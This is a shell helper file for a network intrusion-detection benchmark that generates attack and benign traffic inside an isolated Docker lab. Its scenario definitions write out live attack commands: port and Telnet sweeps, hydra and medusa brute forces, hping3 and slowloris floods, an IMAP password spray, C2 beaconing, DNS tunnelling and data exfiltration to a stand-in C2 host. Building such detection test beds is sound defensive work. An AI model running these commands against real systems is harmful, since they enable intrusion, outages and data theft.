# shellcheck shell=bash
# Shared helpers of the CyberTron benchmark scripts (run_scenarios.sh, adaptivity_demo.sh).
# Source it; do not run it. The caller sets these globals before using the helpers:
#   BENCH_DIR REPO_ROOT LAB_DIR LAB_STATE_DIR LAB(array) WORK CONSOLE API AGENT_CONSOLE TS BUILD GAP
#   and, for the console helpers, EMAIL / PASSWORD (may be empty -> reuse or create a user).
# The helpers set JWT, AGENT_ID and S_* (scenario spec) as documented per function.
#
# SAFETY: every scenario targets lab addresses only (10.77.0.0/16 and the pretend-internet
# 100.66.0.0/16: internal Docker networks with no gateway). Never change the targets to real hosts. See benchmark/README.md.

# Scenario order is the source-IP index (10.77.<repeat>.<100+index>): append new ones at the end.
# shellcheck disable=SC2034  # used by the sourcing scripts
ALL_SCENARIOS=(benign_web benign_ssh port_scan service_scan ssh_bruteforce syn_flood
  http_flood beaconing exfiltration dns_tunnel
  ssh_bruteforce_slow ftp_bruteforce port_scan_connect port_scan_slow udp_scan syn_flood_ssh
  http_flood_slow beacon_slow_http beacon_tls beacon_udp dns_tunnel_b32 dns_tunnel_short
  exfil_chunked exfil_drip
  benign_periodic benign_backup benign_dns_heavy benign_ssh_admin
  ftp_bruteforce_fast http_flood_sustained benign_ftp
  t2_telnet_sweep t2_ping_sweep t2_lateral_smb t2_version_light t2_slow_scan
  t2_telnet_brute t2_webadmin_brute t2_imap_spray t2_udp_flood t2_slowloris t2_icmp_flood
  t2_dns_beacon t2_beacon_long t2_beacon_jitter t2_exfil_dns t2_exfil_burst t2_exfil_icmp
  b2_tv_stream b2_nas_sync b2_game_udp b2_phone_mail b2_speaker_heartbeat b2_update_download)

# Variant sets (docs/CONTRACT.md "Evaluation protocol"). dev = what detectors may be tuned on;
# test = held-out variants with different rates/intervals/ports/domains/protocols, only for final
# scoring; benign = normal traffic incl. look-alikes of each attack (false positives count).
# shellcheck disable=SC2034
DEV_SCENARIOS=(port_scan service_scan ssh_bruteforce syn_flood http_flood beaconing exfiltration dns_tunnel
  ftp_bruteforce_fast http_flood_sustained)
# shellcheck disable=SC2034
TEST_SCENARIOS=(ssh_bruteforce_slow ftp_bruteforce port_scan_connect port_scan_slow udp_scan
  syn_flood_ssh http_flood_slow beacon_slow_http beacon_tls beacon_udp dns_tunnel_b32
  dns_tunnel_short exfil_chunked exfil_drip)
# shellcheck disable=SC2034
BENIGN_SCENARIOS=(benign_web benign_ssh benign_periodic benign_backup benign_dns_heavy benign_ssh_admin
  benign_ftp)
# test_v2 = blind held-out set (README "test_v2"): written from the attacker's side without looking at
# the detectors, their thresholds or any results. Never tune on it. benign_v2 = its household look-alikes.
# shellcheck disable=SC2034
TEST_V2_SCENARIOS=(t2_telnet_sweep t2_ping_sweep t2_lateral_smb t2_version_light t2_slow_scan
  t2_telnet_brute t2_webadmin_brute t2_imap_spray t2_udp_flood t2_slowloris t2_icmp_flood
  t2_dns_beacon t2_beacon_long t2_beacon_jitter t2_exfil_dns t2_exfil_burst t2_exfil_icmp)
# shellcheck disable=SC2034
BENIGN_V2_SCENARIOS=(b2_tv_stream b2_nas_sync b2_game_udp b2_phone_mail b2_speaker_heartbeat
  b2_update_download)

# Lab addresses (fixed in lab/docker-compose.yml).
#   lab 10.77.0.0/16: victim .0.10, client .0.20, attacker .0.66, router .0.254 (home DNS)
#   ext 100.66.0.0/16 (pretend internet, behind the router): c2 .0.99, backup .0.50, cloud (NTP/updates)
#   .0.80; exfiltration drops 100.66.<repeat>.<100+index> (an alias added to c2 for that run only)
#   test_v2: household 10.77.0.30-.49 (NAS .40), isp 100.66.0.120-.124 (CDN, game, mail, speaker, updates)
VICTIM_IP=10.77.0.10
ROUTER_IP=10.77.0.254
C2_IP=100.66.0.99
BACKUP_IP=100.66.0.50
CLOUD_IP=100.66.0.80
EXT_PREFIX=100.66.
NAS_IP=10.77.0.40          # household NAS (SMB-like :445)
CDN_IP=100.66.0.120        # isp: video CDN
GAME_IP=100.66.0.121       # isp: game server (UDP 3074)
MAIL_IP=100.66.0.122       # isp: mail provider (IMAP 143/993)
SPEAKER_IP=100.66.0.123    # isp: smart-speaker cloud (TCP 8883)
UPDATE_IP=100.66.0.124     # isp: software-update CDN
LAB_PASSWORD=sunshine      # lab-only weak password of `labuser` on the victim (see victim.Dockerfile)
SEED=${SEED:-1}            # base seed of the scenario scripts' jitter/payload RNGs (run_scenarios.sh --seed)
# Victim login services for test_v2 (Telnet, IMAP, web admin). Neither account is in any wordlist.
V2_SERVICES="python3 -u /lab/login_services.py --telnet 23 --imap 143 --http-basic 8081 --users labuser:$LAB_PASSWORD,admin:Cam-9f2k-Lab"
# attack_log.csv columns (score.py reads them by name; adaptivity_demo.sh reads column 6 = target_ip)
# shellcheck disable=SC2034
ATTACK_LOG_HEADER="scenario,label,start_utc,end_utc,attacker_ip,target_ip,command,set,src_alias,peers,seed"

log() { printf '\033[1;36m[bench %s]\033[0m %s\n' "$(date +%H:%M:%S)" "$*" >&2; }
die() { printf '\033[1;31m[bench] ERROR:\033[0m %s\n' "$*" >&2; exit 1; }

now_utc() { python3 -c 'import datetime as d; print(d.datetime.now(d.timezone.utc).isoformat(timespec="milliseconds").replace("+00:00","Z"))'; }
json_get() { python3 -c 'import json,sys; d=json.load(sys.stdin); print(eval(sys.argv[1]))' "$1"; }

# api <METHOD> <path> [json-body] -> body on stdout; fails on non-2xx
api() {
  local method="$1" path="$2" body="${3:-}" code
  local args=(-sS -o "$WORK/resp" -w '%{http_code}' -X "$method" "$API$path" -H 'Accept: application/json')
  [[ -n "$body" ]] && args+=(-H 'Content-Type: application/json' --data "$body")
  [[ -n "${JWT:-}" ]] && args+=(-H "Authorization: Bearer $JWT")
  local attempt
  for attempt in 1 2 3 4 5 6 7 8; do  # ride out console restarts (connection refused / 502 / 503)
    code="$(curl "${args[@]}")" || code=000
    [[ "$code" == 000 || "$code" == 5* || "$code" == 429 ]] || break
    if (( attempt < 8 )); then
      if [[ "$code" == 429 ]]; then log "  console rate limit on $path; waiting 15s"; sleep 15
      else sleep $(( attempt * 2 )); fi
    fi
  done
  [[ "$code" != 000 ]] || die "curl $method $path failed (is the console up at $CONSOLE?)"
  [[ "$code" == 2* ]] || die "$method $path -> HTTP $code: $(head -c 300 "$WORK/resp")"
  cat "$WORK/resp"
}

# lab_exec <service> <shell-command>  (runs as root inside the lab container)
lab_exec() { "${LAB[@]}" exec -T "$1" bash -c "$2"; }

# Give a container a per-scenario source IP on its lab NIC and route traffic to each <dst> from it
# (ext hosts via the lab router, lab hosts on-link). A <dst> may be a CIDR (test_v2 sweeps).
# Unique source IPs make attribution exact and stop the console's alert de-duplication
# (one alert per src/dst/tier/kind per window) from hiding a later scenario's detection.
# shellcheck disable=SC2016  # expanded inside the container, not here
SRC_SETUP='lif=$(ip -o -4 addr show | awk '"'"'$4 ~ /^10\.77\./ {print $2; exit}'"'"'); lif=${lif%%@*}'
# shellcheck disable=SC2016
EXT_SETUP='eif=$(ip -o -4 addr show | awk '"'"'$4 ~ /^100\.66\./ {print $2; exit}'"'"'); eif=${eif%%@*}'
set_source() { # <service> <alias> <dst>...
  local svc="$1" alias_ip="$2" d cmd
  shift 2
  cmd="$SRC_SETUP; ip addr add $alias_ip/16 dev \$lif 2>/dev/null || true"
  for d in "$@"; do
    [[ "$d" == */* ]] || d="$d/32"
    if [[ "$d" == "$EXT_PREFIX"* ]]; then
      cmd+="; ip route replace $d via $ROUTER_IP dev \$lif src $alias_ip"
    else
      cmd+="; ip route replace $d dev \$lif src $alias_ip"
    fi
  done
  lab_exec "$svc" "$cmd"
}
clear_source() { # <service> <alias> <dst>...
  local svc="$1" alias_ip="$2" d cmd="$SRC_SETUP"
  shift 2
  for d in "$@"; do [[ "$d" == */* ]] || d="$d/32"; cmd+="; ip route del $d 2>/dev/null || true"; done
  lab_exec "$svc" "$cmd; ip addr del $alias_ip/16 dev \$lif 2>/dev/null || true" || true
  # victim: restore the default path to the pretend internet for its own (non-scenario) traffic
  [[ "$svc" == victim ]] && lab_exec victim "$SRC_SETUP; ip route replace ${EXT_PREFIX}0.0/16 via $ROUTER_IP dev \$lif" || true
}

# scenario_set <name> -> dev | test | benign | test_v2 | benign_v2
scenario_set() {
  local s
  for s in "${DEV_SCENARIOS[@]}"; do [[ "$s" == "$1" ]] && { echo dev; return; }; done
  for s in "${TEST_SCENARIOS[@]}"; do [[ "$s" == "$1" ]] && { echo test; return; }; done
  for s in "${TEST_V2_SCENARIOS[@]}"; do [[ "$s" == "$1" ]] && { echo test_v2; return; }; done
  for s in "${BENIGN_V2_SCENARIOS[@]}"; do [[ "$s" == "$1" ]] && { echo benign_v2; return; }; done
  echo benign
}

# scenario_meta <name> -> "family|expected alert kind(s)|description" for the test_v2 / benign_v2
# scenarios (score.py's SCENARIOS mirrors the family). Expected kinds use the console's kind names.
scenario_meta() {
  case "$1" in
    t2_telnet_sweep) echo "scan|network_sweep|infected device: masscan SYN sweep of 4096 outside addresses on Telnet 23/2323 at 120 pps (Mirai-style)" ;;
    t2_ping_sweep) echo "scan|network_sweep|compromised device: ICMP echo sweep of the home /24, 10 probes/s" ;;
    t2_lateral_smb) echo "lateral|port_scan,network_sweep|lateral movement: TCP connect() scan of 79 LAN hosts on 445/139/3389/5985/22, 12 probes/s" ;;
    t2_version_light) echo "scan|port_scan|nmap -sV --version-light -T3 on 8 ports (Telnet, IMAP, web admin, ...)" ;;
    t2_slow_scan) echo "scan|port_scan|low-and-slow connect() scan: 20 ports, one every 10-40 s (random), ~7.5 min" ;;
    t2_telnet_brute) echo "brute_force|brute_force|medusa Telnet brute force with IoT default credentials, 2 threads, up to 120 s" ;;
    t2_webadmin_brute) echo "brute_force|brute_force|medusa HTTP basic-auth brute force on the camera web admin :8081, 3 threads, up to 90 s" ;;
    t2_imap_spray) echo "brute_force|brute_force|IMAP password spray: 1 login per ~60 s across 8 accounts, ~7.5 min" ;;
    t2_udp_flood) echo "dos|dos|hping3 UDP flood on game-server port 27015, 120 B payload, ~333 pps for 45 s" ;;
    t2_slowloris) echo "http_dos|dos|slowloris: 150 half-open HTTP requests kept alive every ~12 s for 3 min" ;;
    t2_icmp_flood) echo "dos|dos|hping3 ICMP echo flood, 1200 B payload, 400 pps for 30 s" ;;
    t2_dns_beacon) echo "beaconing|botnet|DNS C2 beacon via the home resolver: A check-in every 20 s +-15 %, TXT task fetch every 4th, 6 min" ;;
    t2_beacon_long) echo "beaconing|botnet|HTTPS-like TCP/8443 beacon every 90 s +-30 %, 8 min" ;;
    t2_beacon_jitter) echo "beaconing|botnet|HTTP beacon to :8080 every 15 s +-50 %, 4 min" ;;
    t2_exfil_dns) echo "dns_exfil|dns_tunnel,exfiltration|32 KB file exfiltrated as base64url (iodine-style) NULL queries via the home resolver, 4 q/s" ;;
    t2_exfil_burst) echo "exfiltration|exfiltration|45 MB uploaded to TCP 9001 in 5 bursts of 6 x 1.5 MB, ~55 s apart" ;;
    t2_exfil_icmp) echo "exfiltration|exfiltration|768 KB file smuggled out in 1000-byte ICMP echo payloads, 6 pings/s" ;;
    b2_tv_stream) echo "benign|-|smart TV streaming video: ~2 MB segment every ~4 s from a CDN for 5 min (~110 MB down)" ;;
    b2_nas_sync) echo "benign|-|NAS sync over SMB-like :445 on the LAN: 400 files (~85 MB) in 12 sessions at ~3 MB/s" ;;
    b2_game_udp) echo "benign|-|game console: UDP bursts (~30 pps, 25-45 s matches) to a game server :3074 for 4 min" ;;
    b2_phone_mail) echo "benign|-|phone checking 2 mail accounts over IMAP :993 every 5 min (8 min)" ;;
    b2_speaker_heartbeat) echo "benign|-|smart speaker heartbeat to its cloud (TCP 8883) every 60 s +-2 % for 7 min" ;;
    b2_update_download) echo "benign|-|software update: manifest check + 100 MB image from an update CDN at ~4 MB/s" ;;
    *) echo "||" ;;
  esac
}

# scenario_spec <name> <src_alias> [seed]
#   -> sets S_LABEL S_SERVICE S_ATTACKER S_TARGET S_PEERS(array, routed from the alias) S_TIMEOUT S_CMD
# Attacker-side scenarios: the alias is the attacker. Victim-side ("compromised device" / benign
# device traffic): the alias is the victim, S_ATTACKER is the remote peer (C2/backup/cloud/resolver).
scenario_spec() {
  local name="$1" src="$2" seed="${3:-$SEED}"
  S_SERVICE=attacker; S_LABEL=attack; S_ATTACKER="$src"; S_TARGET="$VICTIM_IP"; S_PEERS=("$VICTIM_IP")
  S_TIMEOUT=120; S_DROP=""
  local py="python3 /lab"
  # Exfiltration goes to a per-run "drop" address on the C2 host (100.66.<repeat>.<100+index>):
  # the console only flags uploads to a destination the device has not talked to in 24 h, and the
  # C2's main address is already familiar from the beaconing scenarios.
  # adaptivity_demo.sh sets EXFIL_TO_C2=1: its story is "block the C2", so exfil goes to the C2 itself.
  local drop="${EXT_PREFIX}${src#10.77.}"
  [[ "${EXFIL_TO_C2:-0}" == 1 ]] && drop="$C2_IP"
  case "$name" in
    # ------------------------------------------------------------------ benign (client -> victim)
    benign_web) S_SERVICE=client; S_LABEL=benign
      S_CMD="/lab/benign_web.sh $VICTIM_IP 40 $seed" ;;
    benign_ssh) S_SERVICE=client; S_LABEL=benign
      S_CMD="/lab/benign_ssh.sh $VICTIM_IP 5 $LAB_PASSWORD $seed" ;;
    benign_ssh_admin) S_SERVICE=client; S_LABEL=benign; S_TIMEOUT=200
      S_CMD="/lab/benign_ssh.sh $VICTIM_IP 5 $LAB_PASSWORD $seed 20 30" ;;
    benign_ftp) S_SERVICE=client; S_LABEL=benign; S_TIMEOUT=150   # brute-force look-alike on port 21
      S_CMD="/lab/benign_ftp.sh $VICTIM_IP 8 $LAB_PASSWORD $seed" ;;
    # ------------------------------------------------------------------ dev attacks
    port_scan)
      S_CMD="nmap -sS -Pn -n -T4 --max-rate 400 --top-ports 1000 -e eth0 -S $src $VICTIM_IP" ;;
    service_scan)
      S_CMD="nmap -sV -Pn -n -T4 -p 21,22,25,80,443,3306,8080 -e eth0 -S $src $VICTIM_IP" ;;
    ssh_bruteforce)
      S_CMD="timeout 60 hydra -I -q -L /lab/users.txt -P /lab/passwords.txt -t 4 -f ssh://$VICTIM_IP || true" ;;
    syn_flood)
      S_CMD="timeout 40 hping3 -q -I eth0 -S -p 80 -i u2000 -c 10000 -a $src $VICTIM_IP || true" ;;
    http_flood)
      S_CMD="ab -q -n 4000 -c 20 -s 10 http://$VICTIM_IP/ | grep -E 'Complete requests|Requests per second' || true" ;;
    ftp_bruteforce_fast)   # dev FTP brute force: 4 threads, dev wordlists, max 60 s (test: -t 2, test lists)
      S_CMD="timeout 60 hydra -I -q -L /lab/users.txt -P /lab/passwords.txt -t 4 -f ftp://$VICTIM_IP || true" ;;
    http_flood_sustained) S_TIMEOUT=90   # dev: ~15-20 new HTTP connections/s for ~40 s (curl, no keep-alive)
      S_CMD="/lab/http_flood.sh $VICTIM_IP 700 0.05" ;;
    # ------------------------------------------------------------------ test attacks (attacker side)
    ssh_bruteforce_slow) S_TIMEOUT=170   # 1 thread, 3 s between connects, other users/passwords
      S_CMD="timeout 150 hydra -I -q -L /lab/users_test.txt -P /lab/passwords_test.txt -t 1 -W 3 -f ssh://$VICTIM_IP || true" ;;
    ftp_bruteforce)   # vsftpd on the victim, port 21
      S_CMD="timeout 90 hydra -I -q -L /lab/users_test.txt -P /lab/passwords_test.txt -t 2 -f ftp://$VICTIM_IP || true" ;;
    port_scan_connect)   # full TCP connect() scan (no raw packets; source via the alias route)
      S_CMD="nmap -sT -Pn -n -T4 --max-rate 300 --top-ports 1000 $VICTIM_IP | tail -n 3" ;;
    port_scan_slow) S_TIMEOUT=200   # -T2 "polite": ~0.4 s between probes
      S_CMD="nmap -sS -Pn -n -T2 --top-ports 150 -e eth0 -S $src $VICTIM_IP | tail -n 3" ;;
    udp_scan) S_TIMEOUT=140
      S_CMD="nmap -sU -Pn -n -T4 --top-ports 50 --max-retries 1 --host-timeout 110s -e eth0 -S $src $VICTIM_IP | tail -n 3" ;;
    syn_flood_ssh)   # other port, half the rate
      S_CMD="timeout 40 hping3 -q -I eth0 -S -p 22 -i u4000 -c 6000 -a $src $VICTIM_IP || true" ;;
    http_flood_slow)   # fewer workers, other page
      S_CMD="ab -q -n 1500 -c 4 -s 10 http://$VICTIM_IP/about.html | grep -E 'Complete requests|Requests per second' || true" ;;
    # ------------------------------------------------------------------ victim -> pretend internet
    beaconing) S_TIMEOUT=240   # dev: HTTP every 5 s +-20 % for 200 s
      S_CMD="$py/beacon.py --c2 $C2_IP --duration 200 --interval 5 --jitter 0.2 --proto http --seed $seed" ;;
    exfiltration)   # dev: 20 MB in 1 MB HTTP POSTs to :80
      S_CMD="$py/exfil.py --host $drop --mode http --port 80 --total-mb 20 --chunk-kb 1024 --interval 0.5 --seed $seed" ;;
    dns_tunnel)   # dev: hex labels, 8 qps, TXT, one domain
      S_CMD="$py/dns_tunnel.py --server $C2_IP --duration 40 --rate 8 --domain t.exfil-lab.test --encoding hex --label-len 60 --bytes-per-query 60 --qtypes TXT --seed $seed" ;;
    beacon_slow_http) S_TIMEOUT=290
      S_CMD="$py/beacon.py --c2 $C2_IP --duration 250 --interval 30 --jitter 0.1 --proto http --path /api/v2/status --seed $seed" ;;
    beacon_tls) S_TIMEOUT=290
      S_CMD="$py/beacon.py --c2 $C2_IP --duration 250 --interval 30 --jitter 0.1 --proto tcp --port 443 --seed $seed" ;;
    beacon_udp) S_TIMEOUT=290
      S_CMD="$py/beacon.py --c2 $C2_IP --duration 250 --interval 30 --jitter 0.1 --proto udp --port 4500 --seed $seed" ;;
    dns_tunnel_b32) S_TIMEOUT=130   # base32, other domain, 2 qps
      S_CMD="$py/dns_tunnel.py --server $C2_IP --duration 90 --rate 2 --domain q.sync-cache.example --encoding b32 --label-len 50 --bytes-per-query 50 --qtypes TXT --seed $seed" ;;
    dns_tunnel_short) S_TIMEOUT=190   # 20-char labels (below a 25-char length rule), mixed qtypes, 1 qps
      S_CMD="$py/dns_tunnel.py --server $C2_IP --duration 150 --rate 1 --domain api.weather-feed.example --encoding b32 --label-len 20 --bytes-per-query 12 --qtypes A,AAAA,CNAME,MX --seed $seed" ;;
    exfil_chunked) S_TIMEOUT=400   # 60 MB, 2 MB POSTs every ~10 s for ~5 min, port 8080
      S_CMD="$py/exfil.py --host $drop --mode http --port 8080 --total-mb 60 --chunk-kb 2048 --interval 9.5 --jitter 0.2 --seed $seed" ;;
    exfil_drip) S_TIMEOUT=290   # ~15 MB as 256 KB HTTPS-like sessions every ~4 s for 4 min
      S_CMD="$py/exfil.py --host $drop --mode tcp --port 443 --total-mb 100 --chunk-kb 256 --interval 4 --jitter 0.25 --duration 240 --seed $seed" ;;
    benign_periodic) S_LABEL=benign; S_TIMEOUT=450   # NTP every 64 s + update check every ~3 min
      S_CMD="$py/periodic.py --ntp $CLOUD_IP --updates $CLOUD_IP --duration 420 --seed $seed" ;;
    benign_backup) S_LABEL=benign; S_TIMEOUT=240   # 80 MB cloud backup: 4 x 20 MB at ~900 KB/s
      S_CMD="$py/exfil.py --host $BACKUP_IP --mode tcp --port 443 --total-mb 80 --chunk-kb 20480 --rate-kbps 900 --interval 3 --jitter 0.3 --seed $seed" ;;
    benign_dns_heavy) S_LABEL=benign; S_TIMEOUT=160   # 200 distinct normal names via the home resolver
      S_CMD="$py/benign_dns.py --server $ROUTER_IP --count 200 --duration 100 --seed $seed" ;;
    # ------------------------------------------------------------------ test_v2 (blind held-out set)
    # Recon / lateral movement from the "infected" victim (the agent sees all of its own probes).
    t2_telnet_sweep) S_SERVICE=victim; S_PEERS=("${EXT_PREFIX}64.0/20"); S_TIMEOUT=140
      # masscan bypasses the kernel: pin it to the lab NIC, the alias and the lab router's MAC.
      S_CMD="$SRC_SETUP; masscan ${EXT_PREFIX}64.0/20 -p23,2323 --rate 120 --adapter \$lif --adapter-ip $src --router-ip $ROUTER_IP --seed $seed --wait 5 2>&1 | grep -v '^ *$' | tail -n 3" ;;
    t2_ping_sweep) S_SERVICE=victim; S_PEERS=("10.77.0.0/24")
      S_CMD="$py/sweep.py icmp --targets 10.77.0.1-254 --exclude $VICTIM_IP --rate 10 --seed $seed" ;;
    t2_lateral_smb) S_SERVICE=victim; S_PEERS=("10.77.0.0/25")
      S_CMD="$py/sweep.py tcp --targets 10.77.0.1-80 --exclude $VICTIM_IP --ports 445,139,3389,5985,22 --rate 12 --timeout 1.5 --seed $seed" ;;
    # Recon / credential attacks / DoS from the attacker against the victim.
    t2_version_light)
      S_CMD="nmap -sV --version-light -Pn -n -T3 -p 21,22,23,80,143,443,3306,8081 -e eth0 -S $src $VICTIM_IP | tail -n 12" ;;
    t2_slow_scan) S_TIMEOUT=500
      S_CMD="$py/slow_scan.py --target $VICTIM_IP --ports 21,22,23,25,53,80,110,139,143,443,445,554,1883,3306,3389,5900,8000,8081,8443,9000 --min-delay 10 --max-delay 40 --duration 460 --seed $seed" ;;
    t2_telnet_brute) S_TIMEOUT=140
      S_CMD="timeout 120 medusa -h $VICTIM_IP -M telnet -U /lab/users_v2.txt -P /lab/passwords_v2.txt -t 2 -f 2>&1 | tail -n 3 || true" ;;
    t2_webadmin_brute) S_TIMEOUT=110
      S_CMD="timeout 90 medusa -h $VICTIM_IP -n 8081 -M http -m DIR:/admin -U /lab/users_v2.txt -P /lab/passwords_v2.txt -t 3 -f 2>&1 | tail -n 3 || true" ;;
    t2_imap_spray) S_TIMEOUT=480
      S_CMD="$py/imap_client.py spray --host $VICTIM_IP --port 143 --users alice,bob,carol,dave,erin,frank,grace,henry --passwords Winter2026,Welcome1,Password123 --interval 60 --jitter 0.1 --duration 450 --seed $seed" ;;
    t2_udp_flood) S_TIMEOUT=70
      S_CMD="timeout 55 hping3 -q -I eth0 --udp -p 27015 -d 120 -i u3000 -c 15000 -a $src $VICTIM_IP 2>&1 | tail -n 2 || true" ;;
    t2_slowloris) S_TIMEOUT=210
      S_CMD="$py/slowloris.py --target $VICTIM_IP --port 80 --sockets 150 --interval 12 --duration 180 --open-rate 10 --seed $seed" ;;
    t2_icmp_flood) S_TIMEOUT=60
      S_CMD="timeout 40 hping3 -q -I eth0 --icmp -d 1200 -i u2500 -c 12000 -a $src $VICTIM_IP 2>&1 | tail -n 2 || true" ;;
    # C2 and exfiltration from the compromised victim.
    t2_dns_beacon) S_SERVICE=victim; S_PEERS=("$ROUTER_IP"); S_TIMEOUT=390
      S_CMD="$py/dns_beacon.py --server $ROUTER_IP --domain cdn-telemetry.example --interval 20 --jitter 0.15 --task-every 4 --duration 360 --seed $seed" ;;
    t2_beacon_long) S_SERVICE=victim; S_PEERS=("$C2_IP"); S_TIMEOUT=520
      S_CMD="$py/beacon.py --c2 $C2_IP --duration 480 --interval 90 --jitter 0.3 --proto tcp --port 8443 --seed $seed" ;;
    t2_beacon_jitter) S_SERVICE=victim; S_PEERS=("$C2_IP"); S_TIMEOUT=270
      S_CMD="$py/beacon.py --c2 $C2_IP --duration 240 --interval 15 --jitter 0.5 --proto http --port 8080 --path /wp-content/plugins/update.php --seed $seed" ;;
    t2_exfil_dns) S_SERVICE=victim; S_PEERS=("$ROUTER_IP"); S_TIMEOUT=170
      S_CMD="$py/dns_tunnel.py --server $ROUTER_IP --duration 150 --rate 4 --domain d.img-cache.example --encoding b64u --label-len 63 --bytes-per-query 140 --total-bytes 32768 --qtypes NULL --seed $seed" ;;
    t2_exfil_burst) S_SERVICE=victim; S_PEERS=("$drop"); S_TIMEOUT=330
      S_CMD="$py/exfil.py --host $drop --mode tcp --port 9001 --total-mb 45 --chunk-kb 1536 --burst 6 --interval 55 --jitter 0.2 --seed $seed" ;;
    t2_exfil_icmp) S_SERVICE=victim; S_PEERS=("$drop"); S_TIMEOUT=170
      S_CMD="$py/icmp_exfil.py --host $drop --file-kb 768 --payload 1000 --rate 6 --seed $seed" ;;
    # ------------------------------------------------------------------ benign_v2 (household devices = the victim)
    b2_tv_stream) S_SERVICE=victim; S_LABEL=benign; S_PEERS=("$CDN_IP"); S_TIMEOUT=330
      S_CMD="$py/download.py stream --host $CDN_IP --duration 300 --segment-kb 2048 --interval 4 --jitter 0.1 --seed $seed" ;;
    b2_nas_sync) S_SERVICE=victim; S_LABEL=benign; S_PEERS=("$NAS_IP"); S_TIMEOUT=200
      S_CMD="$py/nas_sync.py --host $NAS_IP --port 445 --folders 12 --files 400 --total-mb 150 --rate-kbps 3072 --seed $seed" ;;
    b2_game_udp) S_SERVICE=victim; S_LABEL=benign; S_PEERS=("$GAME_IP"); S_TIMEOUT=270
      S_CMD="$py/game_udp.py --host $GAME_IP --port 3074 --duration 240 --pps 30 --seed $seed" ;;
    b2_phone_mail) S_SERVICE=victim; S_LABEL=benign; S_PEERS=("$MAIL_IP"); S_TIMEOUT=500
      S_CMD="$py/imap_client.py check --host $MAIL_IP --port 993 --accounts mum@home.lab:Tulip-Garden-58,dad@home.lab:blue.Kite.2019 --interval 300 --jitter 0.05 --duration 470 --seed $seed" ;;
    b2_speaker_heartbeat) S_SERVICE=victim; S_LABEL=benign; S_PEERS=("$SPEAKER_IP"); S_TIMEOUT=450
      S_CMD="$py/beacon.py --c2 $SPEAKER_IP --duration 420 --interval 60 --jitter 0.02 --proto tcp --port 8883 --seed $seed" ;;
    b2_update_download) S_SERVICE=victim; S_LABEL=benign; S_PEERS=("$UPDATE_IP"); S_TIMEOUT=90
      S_CMD="$py/download.py update --host $UPDATE_IP --total-mb 100 --rate-kbps 4096 --seed $seed" ;;
    *) die "no spec for scenario $name" ;;
  esac
  # test_v2 / benign_v2 victim-side scenarios set S_SERVICE=victim and S_PEERS above.
  if [[ "$name" == t2_* || "$name" == b2_* ]] && [[ "$S_SERVICE" == victim ]]; then
    S_TARGET="$src"; S_ATTACKER="${S_PEERS[0]}"
    [[ "$name" == t2_exfil_burst || "$name" == t2_exfil_icmp ]] && [[ "$drop" != "$C2_IP" ]] && S_DROP="$drop"
    return 0
  fi
  # Victim-side scenarios: the alias lives on the victim, the peer is outside.
  case "$name" in
    beacon* | exfil* | dns_tunnel* | benign_periodic | benign_backup | benign_dns_heavy)
      S_SERVICE=victim; S_TARGET="$src"
      case "$name" in
        benign_periodic) S_PEERS=("$CLOUD_IP") ;;
        benign_backup) S_PEERS=("$BACKUP_IP") ;;
        benign_dns_heavy) S_PEERS=("$ROUTER_IP") ;;
        exfil*) S_PEERS=("$drop"); [[ "$drop" == "$C2_IP" ]] || S_DROP="$drop" ;;
        *) S_PEERS=("$C2_IP") ;;
      esac
      S_ATTACKER="${S_PEERS[0]}" ;;
  esac
}

csv_quote() { local s="${1//\"/\"\"}"; printf '"%s"' "$s"; }

# check_scenarios <name>... : die on a name that is not in ALL_SCENARIOS
check_scenarios() {
  local s
  for s in "$@"; do
    [[ " ${ALL_SCENARIOS[*]} " == *" $s "* ]] || die "unknown scenario '$s' (known: ${ALL_SCENARIOS[*]})"
  done
}

# preflight: docker + python + console health
preflight() {
  command -v docker >/dev/null || die "docker is required"
  command -v python3 >/dev/null || die "python3 is required"
  docker info >/dev/null 2>&1 || die "docker daemon is not running"
  log "console: $CONSOLE (victim agent uses $AGENT_CONSOLE)"
  api GET /health >/dev/null
}

# console_login: reuse/create the benchmark user (EMAIL/PASSWORD), log in -> sets JWT,
# saves benchmark/lab/.bench-credentials.
console_login() {
  CRED_FILE="${CRED_FILE:-$LAB_DIR/.bench-credentials}"
  if [[ -z "$EMAIL" && -f "$CRED_FILE" ]]; then
    # Reuse the benchmark user of a previous run on the same console (registration is rate
    # limited to 5/hour/IP). Each run enrols a fresh agent and is scored by agent_id only.
    local prev_console
    prev_console="$(sed -n 's/^BENCH_CONSOLE=//p' "$CRED_FILE")"
    if [[ "$prev_console" == "$CONSOLE" ]]; then
      EMAIL="$(sed -n 's/^BENCH_EMAIL=//p' "$CRED_FILE")"
      PASSWORD="$(sed -n 's/^BENCH_PASSWORD=//p' "$CRED_FILE")"
      log "reusing benchmark console user $EMAIL (delete $CRED_FILE to create a new one)"
    fi
  fi
  if [[ -z "$EMAIL" ]]; then
    EMAIL="bench-$TS-$(python3 -c 'import secrets; print(secrets.token_hex(3))')@example.com"
    PASSWORD="bench-$(python3 -c 'import secrets; print(secrets.token_urlsafe(12))')"
    JWT=""
    api POST /auth/register "{\"email\":\"$EMAIL\",\"password\":\"$PASSWORD\"}" >/dev/null
    log "created throwaway console user $EMAIL"
  fi
  [[ -n "$PASSWORD" ]] || die "--email needs --password"
  JWT=""
  JWT="$(api POST /auth/login "{\"email\":\"$EMAIL\",\"password\":\"$PASSWORD\"}" | json_get 'd["access_token"]')"
  # Saved (gitignored, 0600): reused by the next run and needed to re-score (README "Re-scoring").
  ( umask 077; mkdir -p "$LAB_STATE_DIR"; printf 'BENCH_EMAIL=%s\nBENCH_PASSWORD=%s\nBENCH_CONSOLE=%s\n' \
      "$EMAIL" "$PASSWORD" "$CONSOLE" >"$CRED_FILE" )
}

# lab_up_and_enroll: (re)start the lab, enrol a fresh victim agent, wait until it ships flows,
# then stay quiet for GAP seconds. Sets AGENT_ID.
lab_up_and_enroll() {
  local enroll_token online=0 flows=0
  enroll_token="$(api POST /agents/enrollment-tokens '{}' | json_get 'd["token"]')"
  rm -rf "$LAB_STATE_DIR"
  mkdir -p "$LAB_STATE_DIR/etc"
  "${LAB[@]}" down -v --remove-orphans >/dev/null 2>&1 || true
  if [[ $BUILD -eq 1 ]]; then
    log "building lab images (first run takes a few minutes)"
    "${LAB[@]}" build -q
  fi
  log "starting lab containers"
  "${LAB[@]}" up -d --no-build >/dev/null

  log "enrolling the victim agent"
  lab_exec victim "cybertron-agent enroll --console '$AGENT_CONSOLE' --token '$enroll_token' \
    --name 'lab-victim-$TS' --config /etc/cybertron/enroll.json >/dev/null && python3 - <<'PY'
import json, os
p = '/etc/cybertron/enroll.json'
cfg = json.load(open(p))
